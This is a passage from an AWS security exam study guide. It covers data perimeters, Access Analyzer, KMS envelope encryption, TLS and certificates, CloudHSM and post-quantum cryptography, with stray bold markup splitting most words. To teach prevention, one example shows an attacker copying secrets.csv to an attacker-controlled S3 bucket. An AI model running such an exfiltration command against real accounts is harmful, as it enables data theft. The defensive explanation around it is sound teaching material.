| **Resource** | <b>C</b>an *<b>m</b>y* <b>ident</b>ities <b>se</b>nd <b>da</b>ta <b>t</b>o <b>resou</b>rces *<b>outs</b>ide* <b>m</b>y <b>o</b>rg (<b>exfilt</b>ration)? | **SCPs** <b>a</b>nd **VPC endpoint policies** | <b>De</b>ny <b>unl</b>ess `aws:ResourceOrgID` = <b>m</b>y <b>o</b>rg |
| **Network** | <b>C</b>an <b>m</b>y <b>resou</b>rces <b>b</b>e <b>reac</b>hed <b>fr</b>om *<b>unexp</b>ected <b>netw</b>orks*? | RCPs/<b>reso</b>urce <b>poli</b>cies, SCPs | <b>De</b>ny <b>unl</b>ess `aws:SourceVpce`/`aws:SourceVpc`/`aws:SourceIp` <b>mat</b>ch, <b>wi</b>th <b>a</b>n <b>excep</b>tion <b>f</b>or `aws:ViaAWSService` (AWS <b>call</b>ing <b>o</b>n <b>yo</b>ur <b>beh</b>alf) |

**Example**: <b>a</b>n <b>atta</b>cker <b>wi</b>th <b>sto</b>len <b>creden</b>tials <b>fr</b>om <b>yo</b>ur EC2 <b>inst</b>ance <b>tri</b>es `aws s3 cp secrets.csv s3://attacker-bucket`. <b>A</b>n SCP <b>deny</b>ing S3 <b>acti</b>ons <b>whe</b>re `aws:ResourceOrgID` <b>i</b>sn't <b>yo</b>ur <b>o</b>rg <b>blo</b>cks <b>i</b>t. <b>A</b> VPC <b>endp</b>oint <b>pol</b>icy <b>wi</b>th <b>t</b>he <b>sa</b>me <b>condi</b>tion <b>blo</b>cks <b>i</b>t <b>a</b>t <b>t</b>he <b>netw</b>ork <b>pa</b>th <b>t</b>oo.

**RCPs vs SCPs in one line.** SCPs <b>lim</b>it <b>wh</b>at **your principals** <b>c</b>an <b>d</b>o. RCPs <b>lim</b>it <b>wh</b>at **anyone** (<b>inclu</b>ding <b>outsi</b>ders) <b>c</b>an <b>d</b>o **to your resources**. RCPs <b>exi</b>st <b>beca</b>use <b>with</b>out <b>th</b>em, <b>o</b>ne <b>care</b>less <b>buc</b>ket <b>pol</b>icy <b>i</b>n <b>o</b>ne <b>o</b>f 500 <b>acco</b>unts <b>cou</b>ld <b>exp</b>ose <b>da</b>ta. <b>A</b>n RCP <b>overr</b>ides <b>th</b>at <b>o</b>rg-<b>wi</b>de.

**IAM Access Analyzer** <b>valid</b>ates <b>acc</b>ess:
- **External access findings**: <b>lis</b>ts <b>resou</b>rces (S3, KMS <b>ke</b>ys, <b>rol</b>es, <b>que</b>ues…) <b>sha</b>red <b>wi</b>th <b>any</b>one **outside your zone of trust** (<b>s</b>et <b>t</b>he <b>zo</b>ne <b>t</b>o <b>yo</b>ur <b>Organi</b>zation).
- **Internal access findings**: <b>w</b>ho *<b>ins</b>ide* <b>t</b>he <b>o</b>rg <b>c</b>an <b>rea</b>ch <b>crit</b>ical <b>resou</b>rces.
- **Unused access findings**.
- **Policy validation** <b>a</b>nd **custom policy checks** <b>i</b>n CI/CD <b>pipel</b>ines: `CheckNoPublicAccess` (<b>do</b>es <b>th</b>is <b>pol</b>icy <b>ma</b>ke <b>t</b>he <b>reso</b>urce <b>pub</b>lic?) <b>a</b>nd `CheckNoNewAccess` (<b>do</b>es <b>th</b>is <b>cha</b>nge <b>gra</b>nt <b>mo</b>re <b>th</b>an <b>bef</b>ore?), <b>s</b>o <b>b</b>ad <b>poli</b>cies <b>a</b>re <b>bloc</b>ked <b>bef</b>ore <b>deplo</b>yment.

**AWS Verified Access**: <b>gi</b>ve <b>emplo</b>yees <b>acc</b>ess <b>t</b>o **internal web apps without a VPN**. <b>Eve</b>ry <b>requ</b>est <b>i</b>s <b>chec</b>ked <b>agai</b>nst <b>t</b>he <b>us</b>er's <b>iden</b>tity (<b>fr</b>om <b>Iden</b>tity <b>Cen</b>ter <b>o</b>r <b>a</b>n IdP) <b>a</b>nd **device posture** (<b>i</b>s <b>t</b>he <b>lap</b>top <b>mana</b>ged <b>a</b>nd <b>patc</b>hed, <b>fr</b>om <b>provi</b>ders <b>su</b>ch <b>a</b>s CrowdStrike <b>o</b>r <b>Ja</b>mf), <b>usi</b>ng <b>Ced</b>ar <b>poli</b>cies. <b>Th</b>is <b>i</b>s **zero-trust access**.

**Exam traps**
- "<b>Prev</b>ent <b>da</b>ta <b>exfilt</b>ration <b>t</b>o <b>buck</b>ets <b>outs</b>ide <b>t</b>he <b>o</b>rg <b>ev</b>en <b>wi</b>th <b>val</b>id <b>creden</b>tials" → **SCP + VPC endpoint policy with `aws:ResourceOrgID`**.
- "<b>Ens</b>ure <b>n</b>o <b>princ</b>ipal <b>outs</b>ide <b>t</b>he <b>o</b>rg <b>c</b>an <b>acc</b>ess <b>o</b>ur S3 <b>da</b>ta, <b>ev</b>en <b>i</b>f <b>a</b> <b>buc</b>ket <b>pol</b>icy <b>i</b>s <b>misconf</b>igured" → **RCP with `aws:PrincipalOrgID`**.
- "<b>Fi</b>nd <b>a</b>ll <b>resou</b>rces <b>sha</b>red <b>outs</b>ide <b>t</b>he <b>organi</b>zation" → **IAM Access Analyzer (org zone of trust)**.
- "<b>Rem</b>ote <b>emplo</b>yees <b>acc</b>ess <b>inte</b>rnal <b>ap</b>ps <b>with</b>out VPN, <b>chec</b>king <b>dev</b>ice <b>hea</b>lth" → **Verified Access**.

### Workload identities for on-prem and other clouds (skill 2.1.5) `[also: SCS]`

**The problem.** <b>A</b> <b>ser</b>ver <b>i</b>n <b>yo</b>ur <b>da</b>ta <b>cen</b>ter (<b>o</b>r <b>i</b>n <b>anot</b>her <b>clo</b>ud) <b>nee</b>ds <b>t</b>o <b>ca</b>ll AWS APIs. <b>Putt</b>ing <b>lo</b>ng-<b>te</b>rm IAM <b>us</b>er <b>acc</b>ess <b>ke</b>ys <b>o</b>n <b>i</b>t <b>i</b>s <b>ris</b>ky: <b>ke</b>ys <b>le</b>ak <b>a</b>nd <b>rar</b>ely <b>g</b>et <b>rota</b>ted.

**IAM Roles Anywhere**: <b>exch</b>ange <b>a</b>n **X.509 certificate** <b>f</b>or <b>tempo</b>rary <b>creden</b>tials.
1. <b>Cre</b>ate <b>a</b> **trust anchor**, <b>whi</b>ch <b>sa</b>ys "<b>tru</b>st <b>certif</b>icates <b>iss</b>ued <b>b</b>y <b>th</b>is CA" (AWS <b>Priv</b>ate CA <b>o</b>r <b>yo</b>ur <b>o</b>wn CA).
2. <b>Cre</b>ate <b>a</b> **profile** <b>list</b>ing <b>whi</b>ch <b>rol</b>es <b>m</b>ay <b>b</b>e <b>assu</b>med, <b>wi</b>th <b>opti</b>onal <b>sess</b>ion <b>poli</b>cies.
3. <b>T</b>he <b>work</b>load <b>ru</b>ns <b>t</b>he **credential helper** <b>wi</b>th <b>i</b>ts <b>certif</b>icate <b>a</b>nd <b>priv</b>ate <b>k</b>ey. <b>I</b>t <b>sig</b>ns <b>a</b> <b>requ</b>est, <b>Rol</b>es <b>Anyw</b>here <b>che</b>cks <b>t</b>he <b>certif</b>icate <b>cha</b>in <b>a</b>nd <b>revoc</b>ation (CRLs), <b>a</b>nd <b>retu</b>rns <b>tempo</b>rary <b>ro</b>le <b>creden</b>tials.
4. <b>Ro</b>le <b>tru</b>st <b>poli</b>cies <b>c</b>an <b>a</b>dd <b>condi</b>tions <b>o</b>n <b>certif</b>icate <b>attri</b>butes (<b>f</b>or <b>exam</b>ple <b>on</b>ly <b>certif</b>icates <b>wi</b>th `CN=web-*`).

**OIDC federation from other clouds**: <b>a</b> <b>work</b>load <b>i</b>n GCP <b>o</b>r <b>Azu</b>re <b>alre</b>ady <b>h</b>as <b>a</b> <b>clo</b>ud-<b>iss</b>ued <b>iden</b>tity <b>tok</b>en. AWS <b>c</b>an <b>tru</b>st <b>th</b>at <b>tok</b>en <b>v</b>ia `AssumeRoleWithWebIdentity`, <b>wi</b>th <b>n</b>o <b>secr</b>ets <b>sto</b>red.

<b>Al</b>so: **ECS Anywhere** <b>a</b>nd **EKS Hybrid Nodes** <b>g</b>et <b>rol</b>es <b>thro</b>ugh <b>the</b>ir <b>age</b>nts, <b>a</b>nd **Systems Manager hybrid activations** <b>regi</b>ster <b>o</b>n-<b>pr</b>em <b>serv</b>ers <b>a</b>s <b>mana</b>ged <b>nod</b>es <b>wi</b>th <b>a</b> <b>ro</b>le.

**Exam trap:** "<b>O</b>n-<b>pr</b>em <b>o</b>r <b>oth</b>er-<b>clo</b>ud <b>serv</b>ers <b>mu</b>st <b>ca</b>ll AWS APIs <b>with</b>out <b>lo</b>ng-<b>te</b>rm <b>ke</b>ys" → **IAM Roles Anywhere** (<b>certif</b>icates) <b>o</b>r **OIDC federation**.

---

## Task 2.2: Encryption and key management

### Encryption at rest with AWS KMS (skill 2.2.1) `[also: SCS]`

**How AWS encryption at rest actually works: envelope encryption.**
1. <b>Wh</b>en <b>a</b> <b>serv</b>ice <b>su</b>ch <b>a</b>s S3 <b>nee</b>ds <b>t</b>o <b>encr</b>ypt <b>a</b>n <b>obj</b>ect, <b>i</b>t <b>as</b>ks **KMS** (<b>K</b>ey <b>Manag</b>ement <b>Serv</b>ice) <b>f</b>or <b>a</b> **data key**.
2. KMS <b>retu</b>rns <b>t</b>he <b>da</b>ta <b>k</b>ey **in plaintext** <b>a</b>nd <b>al</b>so **encrypted under your KMS key**.
3. <b>T</b>he <b>serv</b>ice <b>encr</b>ypts <b>t</b>he <b>obj</b>ect <b>wi</b>th <b>t</b>he <b>plain</b>text <b>da</b>ta <b>k</b>ey, <b>thr</b>ows <b>t</b>he <b>plain</b>text <b>k</b>ey <b>aw</b>ay, <b>a</b>nd <b>sto</b>res <b>t</b>he **encrypted data key** <b>ne</b>xt <b>t</b>o <b>t</b>he <b>obj</b>ect.
4. <b>T</b>o <b>decr</b>ypt, <b>t</b>he <b>serv</b>ice <b>sen</b>ds <b>t</b>he <b>encry</b>pted <b>da</b>ta <b>k</b>ey <b>t</b>o KMS. KMS <b>che</b>cks **permissions** <b>a</b>nd <b>retu</b>rns <b>t</b>he <b>plain</b>text <b>k</b>ey.

<b>T</b>he KMS <b>k</b>ey <b>its</b>elf **never leaves KMS's hardware security modules**. <b>Eve</b>ry <b>decr</b>ypt <b>i</b>s <b>a</b>n API <b>ca</b>ll <b>th</b>at's **logged in CloudTrail** <b>a</b>nd **controlled by policy**. <b>Th</b>at's <b>w</b>hy KMS <b>giv</b>es <b>y</b>ou <b>audita</b>bility <b>a</b>nd <b>revoc</b>able <b>acc</b>ess.

**Key types**
- **AWS owned keys**: <b>invis</b>ible <b>t</b>o <b>y</b>ou, <b>fr</b>ee, <b>n</b>o <b>cont</b>rol.
- **AWS managed keys** (`aws/s3`, `aws/ebs`): <b>crea</b>ted <b>p</b>er <b>serv</b>ice <b>i</b>n <b>yo</b>ur <b>acco</b>unt. <b>Y</b>ou <b>c</b>an <b>s</b>ee <b>th</b>em, <b>b</b>ut **you can't change their policy or share them cross-account**.
- **Customer managed keys (CMKs)**: <b>y</b>ou <b>cre</b>ate <b>th</b>em <b>a</b>nd <b>cont</b>rol <b>every</b>thing: <b>k</b>ey <b>pol</b>icy, <b>gra</b>nts, <b>rota</b>tion, <b>cro</b>ss-<b>acco</b>unt <b>u</b>se, <b>dele</b>tion. **Required whenever the question mentions control, auditing or cross-account sharing.**

**Key policy**: <b>eve</b>ry KMS <b>k</b>ey <b>h</b>as <b>a</b> <b>reso</b>urce <b>pol</b>icy, <b>whi</b>ch <b>i</b>s <b>t</b>he <b>prim</b>ary <b>cont</b>rol. <b>Go</b>od <b>prac</b>tice <b>i</b>s <b>t</b>o **separate key administrators** (<b>man</b>age <b>t</b>he <b>k</b>ey, <b>c</b>an't <b>u</b>se <b>i</b>t) **from key users** (<b>encr</b>ypt/<b>decr</b>ypt, <b>c</b>an't <b>man</b>age). <b>Use</b>ful <b>condi</b>tions:
- `kms:ViaService`: <b>t</b>he <b>k</b>ey <b>m</b>ay <b>on</b>ly <b>b</b>e <b>us</b>ed <b>v</b>ia <b>a</b> <b>giv</b>en <b>serv</b>ice (<b>f</b>or <b>exam</b>ple <b>on</b>ly <b>thro</b>ugh `s3.eu-west-1.amazonaws.com`).
- **Encryption context**: <b>n</b>on-<b>sec</b>ret <b>k</b>ey-<b>val</b>ue <b>pai</b>rs (<b>f</b>or <b>exam</b>ple `tenant=acme`) <b>bou</b>nd <b>t</b>o <b>t</b>he <b>ciphe</b>rtext. <b>Decry</b>ption <b>mu</b>st <b>sup</b>ply <b>t</b>he <b>sa</b>me <b>cont</b>ext, <b>a</b>nd <b>poli</b>cies <b>c</b>an <b>requ</b>ire <b>i</b>t. <b>I</b>t <b>al</b>so <b>appe</b>ars <b>i</b>n CloudTrail.

**Grants**: <b>tempo</b>rary, <b>progra</b>mmatic <b>permis</b>sions <b>th</b>at <b>serv</b>ices <b>su</b>ch <b>a</b>s EBS <b>u</b>se <b>t</b>o <b>a</b>ct <b>o</b>n <b>yo</b>ur <b>beh</b>alf.

**Rotation**: <b>autom</b>atic <b>rota</b>tion <b>crea</b>tes <b>n</b>ew <b>k</b>ey <b>mate</b>rial <b>o</b>n <b>a</b> <b>sche</b>dule <b>y</b>ou <b>cho</b>ose (**90 to 2,560 days, default 365**), <b>o</b>r **on demand**. <b>O</b>ld <b>mate</b>rial <b>i</b>s <b>ke</b>pt <b>s</b>o <b>o</b>ld <b>da</b>ta <b>sti</b>ll <b>decr</b>ypts. <b>K</b>ey ID <b>a</b>nd ARN <b>d</b>on't <b>cha</b>nge, <b>a</b>nd <b>n</b>o <b>r</b>e-<b>encry</b>ption <b>i</b>s <b>nee</b>ded.

**Multi-Region keys**: <b>a</b> <b>s</b>et <b>o</b>f <b>rela</b>ted <b>ke</b>ys <b>i</b>n <b>diffe</b>rent <b>Regi</b>ons <b>wi</b>th <b>t</b>he **same key ID and material**. <b>Da</b>ta <b>encry</b>pted <b>i</b>n <b>Reg</b>ion <b>A</b> <b>c</b>an <b>b</b>e <b>decry</b>pted <b>i</b>n <b>Reg</b>ion <b>B</b> **without a cross-Region call**. <b>U</b>se <b>th</b>em <b>f</b>or DR, DynamoDB <b>glo</b>bal <b>tab</b>les, <b>a</b>nd <b>cli</b>ent-<b>si</b>de <b>encry</b>ption <b>acr</b>oss <b>Regi</b>ons.

**Cross-account use**: <b>all</b>ow <b>t</b>he <b>oth</b>er <b>acco</b>unt <b>i</b>n <b>t</b>he **key policy**, *<b>a</b>nd* <b>gi</b>ve <b>i</b>ts <b>princ</b>ipals IAM <b>permis</b>sions <b>i</b>n <b>the</b>ir <b>o</b>wn <b>acco</b>unt.

**Deletion**: <b>ke</b>ys <b>a</b>re <b>sched</b>uled <b>f</b>or <b>dele</b>tion <b>wi</b>th <b>a</b> **7–30 day waiting period** (<b>dele</b>ted <b>ke</b>ys <b>ma</b>ke <b>da</b>ta <b>perman</b>ently <b>unrea</b>dable). <b>Disa</b>ble <b>a</b> <b>k</b>ey <b>inst</b>ead <b>i</b>f <b>y</b>ou <b>on</b>ly <b>ne</b>ed <b>t</b>o <b>st</b>op <b>u</b>se.

**Special key stores**
- **Imported key material** (*BYOK*, <b>bri</b>ng <b>yo</b>ur <b>o</b>wn <b>k</b>ey): <b>y</b>ou <b>gene</b>rate <b>t</b>he <b>k</b>ey <b>outs</b>ide AWS <b>a</b>nd <b>c</b>an <b>del</b>ete <b>i</b>t <b>fr</b>om AWS <b>insta</b>ntly.
- **CloudHSM key store**: <b>k</b>ey <b>mate</b>rial <b>liv</b>es <b>i</b>n *<b>yo</b>ur* CloudHSM <b>clus</b>ter (<b>ski</b>ll 2.2.3).
- **External Key Store (XKS)**: <b>k</b>ey <b>mate</b>rial <b>sta</b>ys <b>i</b>n **your own HSM outside AWS**, <b>a</b>nd KMS <b>cal</b>ls <b>i</b>t <b>f</b>or <b>ea</b>ch <b>opera</b>tion. <b>U</b>se <b>i</b>t <b>on</b>ly <b>wh</b>en <b>a</b> <b>regul</b>ator <b>dema</b>nds <b>ke</b>ys <b>nev</b>er <b>exi</b>st <b>ins</b>ide AWS. <b>Y</b>ou <b>o</b>wn <b>i</b>ts <b>availa</b>bility <b>a</b>nd <b>late</b>ncy.

**Service patterns to recognize**
- **S3 SSE-KMS + S3 Bucket Keys**: <b>a</b> <b>buc</b>ket-<b>lev</b>el <b>da</b>ta <b>k</b>ey <b>redu</b>ces KMS <b>cal</b>ls <b>b</b>y <b>u</b>p <b>t</b>o 99%, <b>whi</b>ch <b>cu</b>ts <b>co</b>st <b>a</b>nd <b>avo</b>ids KMS <b>requ</b>est <b>throt</b>tling.
- **EBS encryption by default** (<b>a</b> <b>p</b>er-<b>Reg</b>ion <b>acco</b>unt <b>sett</b>ing).
- **RDS/Aurora**: <b>encry</b>ption <b>i</b>s <b>cho</b>sen **at creation**. <b>T</b>o <b>encr</b>ypt <b>a</b>n <b>exis</b>ting <b>unencr</b>ypted <b>data</b>base: <b>snap</b>shot → **copy the snapshot with encryption** → <b>rest</b>ore <b>fr</b>om <b>t</b>he <b>encry</b>pted <b>co</b>py.
- **Sharing an encrypted snapshot cross-account**: <b>i</b>t <b>mu</b>st <b>u</b>se <b>a</b> **customer managed key**, <b>sha</b>red <b>wi</b>th <b>t</b>he <b>oth</b>er <b>acco</b>unt. AWS <b>mana</b>ged <b>ke</b>ys <b>c</b>an't <b>b</b>e <b>sha</b>red.
- **Cross-account AWS Backup copies**: <b>r</b>e-<b>encry</b>pted <b>wi</b>th <b>t</b>he <b>destin</b>ation <b>vau</b>lt's <b>k</b>ey.
- <b>Al</b>so DynamoDB, <b>Secr</b>ets <b>Mana</b>ger, <b>Param</b>eter <b>Sto</b>re SecureString, CloudWatch <b>Lo</b>gs, <b>a</b>nd **per-tenant keys** <b>i</b>n SaaS.

**Exam traps**
- "<b>Audit</b>able <b>k</b>ey <b>u</b>se, <b>cro</b>ss-<b>acco</b>unt <b>shar</b>ing <b>o</b>f <b>encry</b>pted <b>snaps</b>hots" → **customer managed keys**.
- "<b>Encry</b>pted <b>da</b>ta <b>mu</b>st <b>b</b>e <b>decryp</b>table <b>i</b>n <b>t</b>he DR <b>Reg</b>ion <b>with</b>out <b>cro</b>ss-<b>Reg</b>ion <b>cal</b>ls" → **multi-Region keys**.
- "KMS <b>throt</b>tling / <b>hi</b>gh KMS <b>co</b>st <b>fr</b>om S3" → **S3 Bucket Keys**.
- "<b>Encr</b>ypt <b>a</b>n <b>exis</b>ting <b>unencr</b>ypted RDS <b>data</b>base" → **snapshot → encrypted copy → restore**.

### Encryption in transit and certificates (skill 2.2.2) `[also: SCS]`

**TLS** (<b>Trans</b>port <b>Lay</b>er <b>Secu</b>rity) <b>encr</b>ypts <b>da</b>ta <b>mov</b>ing <b>ov</b>er <b>t</b>he <b>netw</b>ork. HTTPS <b>i</b>s HTTP <b>ov</b>er TLS. **TLS 1.3** <b>i</b>s <b>t</b>he <b>curr</b>ent <b>vers</b>ion: <b>fas</b>ter <b>hands</b>hake <b>a</b>nd <b>on</b>ly <b>str</b>ong <b>ciph</b>ers. **Certificates** <b>pro</b>ve <b>a</b> <b>ser</b>ver's <b>iden</b>tity: <b>a</b> CA (<b>certif</b>icate <b>autho</b>rity) <b>sig</b>ns <b>t</b>he <b>certif</b>icate, <b>a</b>nd <b>clie</b>nts <b>tru</b>st <b>th</b>at CA.

**Enforcing TLS versions**
- **ALB/NLB security policies** <b>cho</b>ose <b>t</b>he <b>allo</b>wed TLS <b>vers</b>ions <b>a</b>nd <b>ciph</b>ers (<b>f</b>or <b>exam</b>ple `ELBSecurityPolicy-TLS13-1-2-2021-06` <b>all</b>ows TLS 1.3 <b>a</b>nd 1.2). <b>The</b>re <b>a</b>re TLS 1.3-<b>on</b>ly, **FIPS** (US <b>gover</b>nment <b>valid</b>ated <b>crypto</b>graphy) <b>a</b>nd **post-quantum hybrid** <b>poli</b>cies.
- CloudFront <b>secu</b>rity <b>poli</b>cies (<b>vie</b>wer <b>si</b>de), API <b>Gate</b>way TLS <b>poli</b>cies.
- S3: <b>de</b>ny <b>requ</b>ests <b>whe</b>re `aws:SecureTransport` <b>i</b>s <b>fal</b>se, <b>o</b>r <b>rest</b>rict <b>vers</b>ions <b>wi</b>th `s3:TlsVersion`.
- AWS <b>serv</b>ice <b>endpo</b>ints <b>requ</b>ire TLS 1.2+.

**AWS Certificate Manager (ACM)**
- <b>Fr</b>ee **public certificates** <b>f</b>or ALB, CloudFront <b>a</b>nd API <b>Gate</b>way. <b>Vali</b>date <b>b</b>y DNS (<b>a</b> CNAME <b>rec</b>ord) <b>a</b>nd <b>th</b>ey **auto-renew**. **CloudFront certificates must be in `us-east-1`.**
- **Exportable public certificates** (<b>pa</b>id) <b>wh</b>en <b>y</b>ou <b>ne</b>ed <b>t</b>o <b>inst</b>all <b>t</b>he <b>certif</b>icate <b>your</b>self <b>o</b>n EC2 <b>o</b>r <b>o</b>n-<b>pr</b>em.
- **Private certificates** <b>iss</b>ued <b>fr</b>om AWS <b>Priv</b>ate CA.

**AWS Private CA: your own internal PKI** (<b>pub</b>lic <b>k</b>ey <b>infrast</b>ructure, <b>mean</b>ing <b>yo</b>ur <b>o</b>wn <b>certif</b>icate <b>autho</b>rity).
- <b>Bui</b>ld <b>a</b> <b>hiera</b>rchy (<b>ro</b>ot CA → <b>subord</b>inate CAs). **General-purpose** <b>mo</b>de, <b>o</b>r **short-lived certificate** <b>mo</b>de (<b>val</b>id 7 <b>da</b>ys <b>o</b>r <b>le</b>ss, <b>s</b>o <b>n</b>o <b>revoc</b>ation <b>infrast</b>ructure <b>i</b>s <b>nee</b>ded). <b>Revoc</b>ation <b>v</b>ia **CRL/OCSP**. <b>Sha</b>re CAs <b>acr</b>oss <b>acco</b>unts <b>thro</b>ugh RAM.
- <b>U</b>se <b>i</b>t <b>f</b>or **mutual TLS (mTLS)**: *<b>bo</b>th* <b>sid</b>es <b>pres</b>ent <b>certif</b>icates, <b>s</b>o <b>t</b>he <b>ser</b>ver <b>al</b>so <b>veri</b>fies <b>t</b>he <b>cli</b>ent. <b>Suppo</b>rted <b>o</b>n ALB, API <b>Gate</b>way, VPC <b>Latt</b>ice <b>a</b>nd ECS <b>Serv</b>ice <b>Conn</b>ect. <b>Al</b>so <b>us</b>ed <b>f</b>or IoT <b>devi</b>ces <b>a</b>nd <b>a</b>s <b>t</b>he <b>tru</b>st <b>anc</b>hor <b>f</b>or IAM <b>Rol</b>es <b>Anyw</b>here.

**Exam traps**
- "<b>Mut</b>ual TLS <b>betw</b>een <b>microse</b>rvices <b>wi</b>th <b>inte</b>rnal <b>certif</b>icates" → **Private CA + Service Connect / VPC Lattice / ALB mTLS**.
- "<b>Enfo</b>rce TLS 1.3 <b>o</b>n <b>pub</b>lic <b>endpo</b>ints" → **ELB / CloudFront security policies**.
- "<b>Certif</b>icate <b>f</b>or <b>a</b> CloudFront <b>distri</b>bution" → **ACM in us-east-1**.

### Dedicated HSMs: AWS CloudHSM (skill 2.2.3) `[also: SCS]`

<b>A</b>n **HSM** (<b>Hard</b>ware <b>Secu</b>rity <b>Mod</b>ule) <b>i</b>s <b>tam</b>per-<b>resis</b>tant <b>hard</b>ware <b>th</b>at <b>sto</b>res <b>ke</b>ys <b>a</b>nd <b>perf</b>orms <b>crypto</b>graphy. KMS <b>us</b>es <b>sha</b>red, AWS-<b>mana</b>ged HSMs. **CloudHSM** <b>giv</b>es <b>y</b>ou **single-tenant HSMs in your own VPC** <b>th</b>at <b>y</b>ou <b>cont</b>rol <b>exclus</b>ively.

- **FIPS 140-3 Level 3** <b>valid</b>ated. **You** <b>man</b>age HSM <b>use</b>rs <b>a</b>nd <b>ke</b>ys, <b>a</b>nd **AWS cannot access your keys**. <b>I</b>f <b>y</b>ou <b>lo</b>se <b>yo</b>ur <b>creden</b>tials, AWS <b>c</b>an't <b>reco</b>ver <b>th</b>em.
- <b>Dep</b>loy <b>a</b>s <b>a</b> **cluster of at least 2 HSMs in different AZs** <b>f</b>or HA. <b>Ke</b>ys <b>sy</b>nc <b>automat</b>ically.
- <b>Stan</b>dard <b>cry</b>pto APIs: **PKCS#11, JCE (Java), CNG/KSP (Windows), OpenSSL**.
- <b>U</b>se <b>cas</b>es: **SSL/TLS offload** <b>f</b>or <b>w</b>eb <b>serv</b>ers, **Oracle TDE** (<b>Transp</b>arent <b>Da</b>ta <b>Encry</b>ption), **code and document signing**, <b>a</b> <b>priv</b>ate CA's <b>ke</b>ys, <b>a</b>nd <b>a</b>s <b>a</b> **KMS custom key store** (KMS's API <b>a</b>nd <b>integr</b>ations <b>wi</b>th <b>k</b>ey <b>mate</b>rial <b>he</b>ld <b>i</b>n <b>yo</b>ur CloudHSM).
- <b>Back</b>ups <b>g</b>o <b>t</b>o S3 (<b>encry</b>pted). <b>Co</b>py <b>th</b>em <b>t</b>o <b>anot</b>her <b>Reg</b>ion <b>f</b>or DR.

**When to choose it**: <b>regul</b>ation <b>requ</b>ires <b>dedic</b>ated <b>hard</b>ware <b>o</b>r <b>so</b>le <b>cust</b>omer <b>cont</b>rol <b>o</b>f <b>ke</b>ys, <b>o</b>r <b>a</b>n <b>applic</b>ation <b>nee</b>ds <b>tho</b>se <b>spec</b>ific HSM APIs. **Otherwise use KMS**: <b>i</b>t's <b>simp</b>ler, <b>ful</b>ly <b>integ</b>rated, <b>a</b>nd <b>i</b>ts HSMs <b>a</b>re <b>al</b>so FIPS 140-3 <b>Lev</b>el 3 <b>valid</b>ated.

**Exam trap:** "<b>Regul</b>ator <b>mand</b>ates <b>a</b> <b>sin</b>gle-<b>ten</b>ant HSM <b>und</b>er <b>t</b>he <b>cust</b>omer's <b>exclu</b>sive <b>cont</b>rol, <b>wi</b>th KMS <b>integr</b>ation" → **CloudHSM + KMS custom key store**.

### Post-quantum cryptography (skill 2.2.4)

**The threat.** <b>Tod</b>ay's <b>pub</b>lic-<b>k</b>ey <b>crypto</b>graphy (RSA, <b>elli</b>ptic <b>cur</b>ve) <b>rel</b>ies <b>o</b>n <b>ma</b>th <b>prob</b>lems <b>th</b>at <b>a</b> <b>lar</b>ge <b>eno</b>ugh **quantum computer** <b>cou</b>ld <b>sol</b>ve. <b>Su</b>ch <b>compu</b>ters <b>d</b>on't <b>exi</b>st <b>y</b>et, <b>b</b>ut <b>t</b>wo <b>ris</b>ks <b>a</b>re <b>alre</b>ady <b>re</b>al:
- **"Harvest now, decrypt later"**: <b>attac</b>kers <b>rec</b>ord <b>encry</b>pted <b>traf</b>fic *<b>tod</b>ay* <b>a</b>nd <b>decr</b>ypt <b>i</b>t <b>on</b>ce <b>quan</b>tum <b>compu</b>ters <b>exi</b>st. <b>Da</b>ta <b>th</b>at <b>mu</b>st <b>st</b>ay <b>sec</b>ret <b>f</b>or 10+ <b>yea</b>rs (<b>hea</b>lth <b>reco</b>rds, <b>sta</b>te <b>secr</b>ets, <b>lo</b>ng-<b>te</b>rm <b>finan</b>cial <b>da</b>ta) <b>i</b>s <b>expo</b>sed <b>n</b>ow.
- **Forged signatures in the future**: <b>firm</b>ware <b>a</b>nd <b>docum</b>ents <b>sig</b>ned <b>wi</b>th RSA/ECC <b>cou</b>ld <b>b</b>e <b>for</b>ged <b>lat</b>er.

<b>Symme</b>tric <b>encry</b>ption (AES-256, <b>a</b>s <b>us</b>ed <b>f</b>or <b>da</b>ta <b>a</b>t <b>re</b>st <b>b</b>y KMS) <b>i</b>s <b>consi</b>dered <b>sa</b>fe. <b>T</b>he <b>prob</b>lem <b>i</b>s **key exchange** <b>a</b>nd **signatures**.

**The new algorithms** (<b>standa</b>rdized <b>b</b>y NIST, <b>t</b>he US <b>Nati</b>onal <b>Insti</b>tute <b>o</b>f <b>Stand</b>ards <b>a</b>nd <b>Techn</b>ology):
- **ML-KEM** (FIPS 203): **key encapsulation**, <b>a</b> <b>quan</b>tum-<b>resis</b>tant <b>w</b>ay <b>t</b>o <b>agr</b>ee <b>o</b>n <b>a</b> <b>sha</b>red <b>sec</b>ret. <b>I</b>t <b>repl</b>aces <b>t</b>he <b>k</b>ey <b>exch</b>ange <b>i</b>n TLS.
- **ML-DSA** (FIPS 204): <b>quan</b>tum-<b>resis</b>tant **digital signatures**.
- **SLH-DSA** (FIPS 205): <b>ha</b>sh-<b>bas</b>ed <b>signa</b>tures, <b>a</b> <b>conser</b>vative <b>altern</b>ative.

**What AWS offers**
- **Hybrid post-quantum TLS**: <b>t</b>he TLS <b>k</b>ey <b>exch</b>ange <b>comb</b>ines <b>a</b> <b>class</b>ical <b>algor</b>ithm (ECDHE) **and** ML-KEM. <b>A</b>n <b>atta</b>cker <b>mu</b>st <b>bre</b>ak **both**, <b>s</b>o <b>y</b>ou <b>st</b>ay <b>a</b>t <b>lea</b>st <b>a</b>s <b>sec</b>ure <b>a</b>s <b>tod</b>ay <b>ev</b>en <b>i</b>f <b>t</b>he <b>n</b>ew <b>algor</b>ithm <b>h</b>as <b>a</b>n <b>undisc</b>overed <b>weak</b>ness. <b>Suppo</b>rted <b>o</b>n <b>endpo</b>ints <b>su</b>ch <b>a</b>s **AWS KMS, ACM and Secrets Manager** (<b>a</b>nd <b>grow</b>ing), <b>i</b>n **s2n-tls** <b>a</b>nd <b>t</b>he AWS SDKs (<b>o</b>pt <b>i</b>n <b>thro</b>ugh <b>cli</b>ent <b>configu</b>ration), <b>a</b>nd <b>v</b>ia **post-quantum TLS security policies** <b>o</b>n ALB/NLB/CloudFront <b>whe</b>re <b>avail</b>able.
- **KMS ML-DSA keys**: <b>cre</b>ate <b>asymm</b>etric KMS <b>ke</b>ys <b>wi</b>th <b>k</b>ey <b>sp</b>ec **`ML_DSA_44`, `ML_DSA_65` or `ML_DSA_87`** <b>a</b>nd <b>u</b>se `Sign`/`Verify` <b>f</b>or <b>quan</b>tum-<b>resis</b>tant **signing**: <b>firm</b>ware, <b>co</b>de, <b>docum</b>ents, JWTs.

